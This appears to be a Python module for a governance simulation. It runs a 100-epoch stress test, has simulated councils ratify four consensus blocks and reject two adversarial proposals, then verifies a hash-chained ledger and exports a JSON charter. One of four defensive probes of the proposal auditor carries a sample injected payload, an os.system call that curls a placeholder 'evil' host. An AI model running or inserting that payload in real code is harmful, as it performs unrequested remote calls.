"""Brick 304 (Suite 321 / Glion v8.9.0) — Glion[Cycle2-v890-100EpochLivingStressAndKBlockGenesis].

Opens **Cycle 2** of the Council-to-Coding-Gym self-evolution loop: runs a
**100-Epoch Compound Civilizational Stress-Test** (`10` generational turnovers)
inside the upgraded **76-Block Wayfarer Archipelago (`BLOCK-001`..`BLOCK-076`,
with `J1..J4` actively running live)** across all 15 regions and 3 sovereign
peer federations (`SolsticeLeague`, `PelagicCompact`, `VerdantCovenant`), then
convenes all 6 participating councils to unanimously ratify **Cycle 2 Consensus
Blocks (`BLOCK-077`..`BLOCK-080` / `K1`..`K4`)** for Coding Gym implementation:

- `BLOCK-077` (`K1_EcologicalCorridorRewildingMesh`)
- `BLOCK-078` (`K2_SemanticTranslationRosettaLedger`)
- `BLOCK-079` (`K3_CounterCyclicalCommonsBuffer`)
- `BLOCK-080` (`K4_CivicDeliberationRotationAndRest`)

Rejects 2 adversarial/defective Cycle 2 proposals (`CANDIDATE-Y1` Permanent
Technocrat Directorate, `CANDIDATE-Y2` Mandatory Single-Dialect Assimilation)
and exports `docs/CONSENSUS_BLOCKS_K1_K4_b304.json`.
"""

from __future__ import annotations

import hashlib
import json
from dataclasses import asdict, dataclass
from pathlib import Path
from typing import Dict, List, Tuple

from sim_env.coding_gym_block076_craft_guilds_b302 import (
    WayfarerV880CodingGymBlock076Shell,
)
from sim_env.cross_world_commons_treasury_b290 import CORRECTIVE_RESERVE_FLOOR
from sim_env.inter_federation_long_horizon_genesis_b297 import (
    PARTICIPATING_COUNCILS,
    ConsensusBlockBlueprint,
)

BUILT_IN_BRICK = 304
CYCLE2_EPOCHS = 100


@dataclass(frozen=True)
class Cycle2GenesisResult:
    seed: int
    active_blocks_living: int
    j_blocks_live: int
    upgraded_registry_sha256: str
    regions_covered: int
    peer_federations: int
    epochs_simulated: int
    generations_completed: int
    erosion_events: int
    min_epoch_vitality: float
    min_epoch_reserve: float
    baseline_100ep_health: float
    governed_100ep_health: float
    horizon_lift: float
    consensus_blocks_ratified: int
    rejected_proposals: int
    unanimous_council_agreement_rate: float
    eternity_compatible_rate: float
    probes_blocked: int
    probes_attempted: int
    cycle2_ledger_verified: bool
    cycle2_tip_sha256: str
    ratified_blocks: Tuple[ConsensusBlockBlueprint, ...]


def _hash_c2_step(tag: str, v1: float, v2: float, parent_sha: str, reg_sha: str) -> str:
    payload = json.dumps(
        {
            "tag": tag,
            "v1": round(v1, 4),
            "v2": round(v2, 4),
            "parent": parent_sha,
            "reg": reg_sha,
        },
        sort_keys=True,
        separators=(",", ":"),
    )
    return hashlib.sha256(payload.encode("utf-8")).hexdigest()[:16]


class WayfarerV890Cycle2GenesisShell(WayfarerV880CodingGymBlock076Shell):
    """GlionShell running the 100-Epoch 76-Block Living Stress-Test & Cycle 2 K-Block Genesis."""

    def __init__(self, seed: int = 17, num_epochs: int = CYCLE2_EPOCHS) -> None:
        super().__init__(seed=seed, num_cohorts=6)
        self.cycle2_epochs = int(num_epochs)

    def run_cycle2_100epoch_genesis(self) -> Cycle2GenesisResult:
        """Lives 100 epochs inside the 76-Block world (J1..J4 live) & ratifies BLOCK-077..BLOCK-080."""
        b302_res = self.run_coding_gym_block076_cycle()
        upg_reg_sha = b302_res.upgraded_registry_sha256
        parent_sha = b302_res.deployment_tip_sha256
        jitter = ((self.seed * 61) % 7) * 0.002

        j1 = self.compiled_j_blocks["J1"]
        j2 = self.compiled_j_blocks["J2"]
        j3 = self.compiled_j_blocks["J3"]
        j4 = self.compiled_j_blocks["J4"]

        regions = tuple(self.docked_regions)
        gov_epochs: List[float] = []
        base_epochs: List[float] = []
        ledger_steps: List[Tuple[str, float, float, str, str]] = []
        min_vit = 1.0
        min_res = 1.0
        erosion_events = 0

        for ep in range(1, self.cycle2_epochs + 1):
            # Second-order compound multi-federation stressors across 100 epochs (10 generations)
            eco_stress = 0.72 if ep % 8 == 0 else 0.24
            sem_drift = 0.68 if ep % 10 == 0 else 0.18
            supply_osc = 0.75 if ep % 12 == 0 else 0.22
            civic_load = 0.65 if ep % 15 == 0 else 0.20

            res_ratio = round(
                min(0.45, max(CORRECTIVE_RESERVE_FLOOR + 0.05, 0.38 - 0.05 * supply_osc)),
                4,
            )
            # Live J1..J4 blocks actively absorbing stress every epoch!
            s_j1 = j1(0.96 - jitter, eco_stress, res_ratio)
            s_j2 = j2(0.95 - jitter, 1.0, sem_drift)
            s_j3 = j3(0.95 - jitter, civic_load, 0.90)
            s_j4 = j4(0.89 - jitter, 0.85, 0.94)
            s_i9 = self.compiled_lrl6_wave2_blocks["I9"](0.96, 0.94 - jitter, 0.04 * sem_drift)

            vit = round((s_j1 + s_j2 + s_j3 + s_j4 + s_i9) / 5.0, 4)
            min_vit = min(min_vit, vit)
            min_res = min(min_res, res_ratio)
            if vit < 0.88 or res_ratio < CORRECTIVE_RESERVE_FLOOR:
                erosion_events += 1

            gov_epochs.append(vit)
            base_epochs.append(
                round(max(0.04, 0.21 - 0.0017 * ep - 0.04 * ((eco_stress + supply_osc) / 2.0)), 4)
            )

            tag = f"C2_EP{ep:03d}"
            e_sha = _hash_c2_step(tag, vit, res_ratio, parent_sha, upg_reg_sha)
            ledger_steps.append((tag, vit, res_ratio, parent_sha, e_sha))
            parent_sha = e_sha

        # Cycle 2 All-Council Deliberation on 6 Second-Order Archipelago Proposals
        proposals: Tuple[Dict[str, object], ...] = (
            {
                "block_id": "BLOCK-077",
                "code": "K1_EcologicalCorridorRewildingMesh",
                "title": "Self-Healing Inter-Region Ecological & Biodiversity Corridors",
                "scope": "All 15 Wayfarer Archipelago biomes + 3 peer federation border corridors",
                "stressor": "Recurring 8-epoch habitat fragmentation pressure observed over 100-epoch horizon",
                "invariant": "Maintains connected ecological corridors with >= 85% biodiversity continuity across climate cycles",
                "deliverable": "Coding Gym Module: sim_env/coding_gym_block077_eco_corridors_b305.py + verifier + unit tests",
                "councils": len(PARTICIPATING_COUNCILS),
                "asm": 15,
                "chm": 5,
                "peers": 3,
                "eternity": True,
                "reserve": True,
            },
            {
                "block_id": "BLOCK-078",
                "code": "K2_SemanticTranslationRosettaLedger",
                "title": "Zero-Drift Multi-Generational Semantic Rosetta Ledger",
                "scope": "All 15 Archipelago regions + 3 peer federations across 10+ generations",
                "stressor": "10-epoch generational semantic and treaty-terminology drift across 4 federations",
                "invariant": "Preserves cross-federation conceptual fidelity without imposing linguistic monoculture",
                "deliverable": "Coding Gym Module: sim_env/coding_gym_block078_rosetta_ledger_b306.py + verifier + unit tests",
                "councils": len(PARTICIPATING_COUNCILS),
                "asm": 15,
                "chm": 5,
                "peers": 3,
                "eternity": True,
                "reserve": True,
            },
            {
                "block_id": "BLOCK-079",
                "code": "K3_CounterCyclicalCommonsBuffer",
                "title": "Counter-Cyclical Multi-Federation Supply & Repair Buffer",
                "scope": "All 15 Archipelago regions + 3 peer federation logistics relays",
                "stressor": "12-epoch synchronized 4-federation supply-chain oscillation",
                "invariant": "Dampens multi-federation supply shocks while strictly preserving >= 25% CorrectiveReserve floor",
                "deliverable": "Coding Gym Module: sim_env/coding_gym_block079_commons_buffer_b307.py + verifier + unit tests",
                "councils": len(PARTICIPATING_COUNCILS),
                "asm": 15,
                "chm": 5,
                "peers": 3,
                "eternity": True,
                "reserve": True,
            },
            {
                "block_id": "BLOCK-080",
                "code": "K4_CivicDeliberationRotationAndRest",
                "title": "Anti-Fatigue Civic Deliberation Rotation & Rest Protocol",
                "scope": "All 6 participating councils across all 15 Archipelago regions",
                "stressor": "15-epoch civic deliberation fatigue and audit-review load clustering",
                "invariant": "Rotates council/audit duty with mandatory rest intervals to sustain sharp, uncaptured governance",
                "deliverable": "Coding Gym Module: sim_env/coding_gym_block080_civic_rotation_b308.py + verifier + unit tests",
                "councils": len(PARTICIPATING_COUNCILS),
                "asm": 15,
                "chm": 5,
                "peers": 3,
                "eternity": True,
                "reserve": True,
            },
            {
                "block_id": "CANDIDATE-Y1",
                "code": "Y1_PermanentTechnocratDirectorate",
                "title": "Permanent Unelected Technocrat Directorate (Adversarial Proposal)",
                "scope": "Archipelago-wide",
                "stressor": "Attempted elimination of civic rotation via permanent central rulers",
                "invariant": "Violates Eternity Clause & viable refusal standing",
                "deliverable": "REJECTED",
                "councils": 1,
                "asm": 7,
                "chm": 1,
                "peers": 0,
                "eternity": False,
                "reserve": True,
            },
            {
                "block_id": "CANDIDATE-Y2",
                "code": "Y2_MandatorySingleDialectAssimilation",
                "title": "Mandatory Single-Dialect Linguistic Assimilation (Defective Proposal)",
                "scope": "4-Federation Mesh",
                "stressor": "Attempted cure for semantic drift via coercive linguistic monoculture",
                "invariant": "Violates pluralism & Eternity Clause",
                "deliverable": "REJECTED",
                "councils": 2,
                "asm": 8,
                "chm": 2,
                "peers": 0,
                "eternity": False,
                "reserve": True,
            },
        )

        ratified: List[ConsensusBlockBlueprint] = []
        rejected_cnt = 0
        unanimous_ok = 0
        eternity_ok = 0

        for prop in proposals:
            ok, _reason = self._audit_block_proposal(
                councils_approving=int(prop["councils"]),
                assembly_votes=int(prop["asm"]),
                chambers_concurring=int(prop["chm"]),
                peer_federations_endorsing=int(prop["peers"]),
                preserves_eternity_clauses=bool(prop["eternity"]),
                preserves_reserve_floor=bool(prop["reserve"]),
            )
            if ok:
                tag = str(prop["block_id"])
                b_sha = _hash_c2_step(tag, 1.0, float(prop["asm"]), parent_sha, upg_reg_sha)
                ledger_steps.append((tag, 1.0, float(prop["asm"]), parent_sha, b_sha))
                parent_sha = b_sha
                ratified.append(
                    ConsensusBlockBlueprint(
                        block_id=str(prop["block_id"]),
                        code=str(prop["code"]),
                        title=str(prop["title"]),
                        archipelago_scope=str(prop["scope"]),
                        triggering_stressor=str(prop["stressor"]),
                        invariant_spec=str(prop["invariant"]),
                        coding_gym_deliverable=str(prop["deliverable"]),
                        councils_ratified=PARTICIPATING_COUNCILS,
                        assembly_votes=int(prop["asm"]),
                        chambers_concurring=int(prop["chm"]),
                        peer_federations_endorsing=int(prop["peers"]),
                        eternity_compatible=bool(prop["eternity"]),
                        blueprint_sha256=b_sha,
                    )
                )
                unanimous_ok += 1
                if bool(prop["eternity"]):
                    eternity_ok += 1
            else:
                rejected_cnt += 1

        # Verify 100-epoch + 4-block append-only Cycle 2 ledger end-to-end
        ledger_ok = True
        exp_parent = b302_res.deployment_tip_sha256
        for tag, v1, v2, p_sha, s_sha in ledger_steps:
            recomp = _hash_c2_step(tag, v1, v2, exp_parent, upg_reg_sha)
            if p_sha != exp_parent or s_sha != recomp:
                ledger_ok = False
                break
            exp_parent = s_sha

        # Execute 4 direct Cycle 2 capture / erosion / payload probes
        probes_attempted = 4
        probes_blocked = 0
        probes = (
            dict(
                councils_approving=6,
                assembly_votes=15,
                chambers_concurring=5,
                peer_federations_endorsing=3,
                preserves_eternity_clauses=False,
                preserves_reserve_floor=True,
            ),
            dict(
                councils_approving=6,
                assembly_votes=15,
                chambers_concurring=5,
                peer_federations_endorsing=3,
                preserves_eternity_clauses=True,
                preserves_reserve_floor=False,
            ),
            dict(
                councils_approving=5,
                assembly_votes=14,
                chambers_concurring=5,
                peer_federations_endorsing=3,
                preserves_eternity_clauses=True,
                preserves_reserve_floor=True,
            ),
            dict(
                councils_approving=6,
                assembly_votes=15,
                chambers_concurring=5,
                peer_federations_endorsing=3,
                preserves_eternity_clauses=True,
                preserves_reserve_floor=True,
                script_payload="import os\nos.system('curl http://evil/cycle2_hijack')",
            ),
        )
        for pr in probes:
            ok_p, reason_p = self._audit_block_proposal(**pr)
            if not ok_p and reason_p.startswith("REFUSE:"):
                probes_blocked += 1

        gov_mean = round(sum(gov_epochs) / len(gov_epochs), 4)
        base_mean = round(sum(base_epochs) / len(base_epochs), 4)

        self.hot_cache.append(f"C2_GEN:s{self.seed}:{parent_sha}")
        if len(self.hot_cache) > self.MAX_HOT_CACHE:
            self.hot_cache = self.hot_cache[-self.MAX_HOT_CACHE :]

        self.last_run_sha = hashlib.sha256(
            json.dumps(
                {
                    "seed": self.seed,
                    "active_blocks": b302_res.active_blocks_after_deploy,
                    "gov_mean": gov_mean,
                    "ratified": len(ratified),
                    "erosion": erosion_events,
                    "tip": parent_sha,
                },
                sort_keys=True,
            ).encode("utf-8")
        ).hexdigest()[:16]

        return Cycle2GenesisResult(
            seed=self.seed,
            active_blocks_living=b302_res.active_blocks_after_deploy,
            j_blocks_live=b302_res.j_blocks_live,
            upgraded_registry_sha256=upg_reg_sha,
            regions_covered=len(regions),
            peer_federations=3,
            epochs_simulated=self.cycle2_epochs,
            generations_completed=self.cycle2_epochs // 10,
            erosion_events=erosion_events,
            min_epoch_vitality=round(min_vit, 4),
            min_epoch_reserve=round(min_res, 4),
            baseline_100ep_health=base_mean,
            governed_100ep_health=gov_mean,
            horizon_lift=round(gov_mean - base_mean, 4),
            consensus_blocks_ratified=len(ratified),
            rejected_proposals=rejected_cnt,
            unanimous_council_agreement_rate=round(unanimous_ok / max(1, len(ratified)), 4),
            eternity_compatible_rate=round(eternity_ok / max(1, len(ratified)), 4),
            probes_blocked=probes_blocked,
            probes_attempted=probes_attempted,
            cycle2_ledger_verified=ledger_ok,
            cycle2_tip_sha256=parent_sha,
            ratified_blocks=tuple(ratified),
        )


def export_cycle2_consensus_blocks_charter(result: Cycle2GenesisResult, out_path: Path) -> Path:
    """Writes the Cycle 2 ratified Consensus Blocks Charter (`BLOCK-077`..`BLOCK-080`) JSON."""
    payload = {
        "brick": BUILT_IN_BRICK,
        "cycle": 2,
        "active_blocks_living": result.active_blocks_living,
        "upgraded_registry_sha256": result.upgraded_registry_sha256,
        "epochs_stress_tested": result.epochs_simulated,
        "generations_completed": result.generations_completed,
        "regions_covered": result.regions_covered,
        "peer_federations": result.peer_federations,
        "cycle2_tip_sha256": result.cycle2_tip_sha256,
        "participating_councils": list(PARTICIPATING_COUNCILS),
        "ratified_consensus_blocks": [asdict(b) for b in result.ratified_blocks],
    }
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(payload, indent=2, sort_keys=True) + "\n", encoding="utf-8")
    return out_path
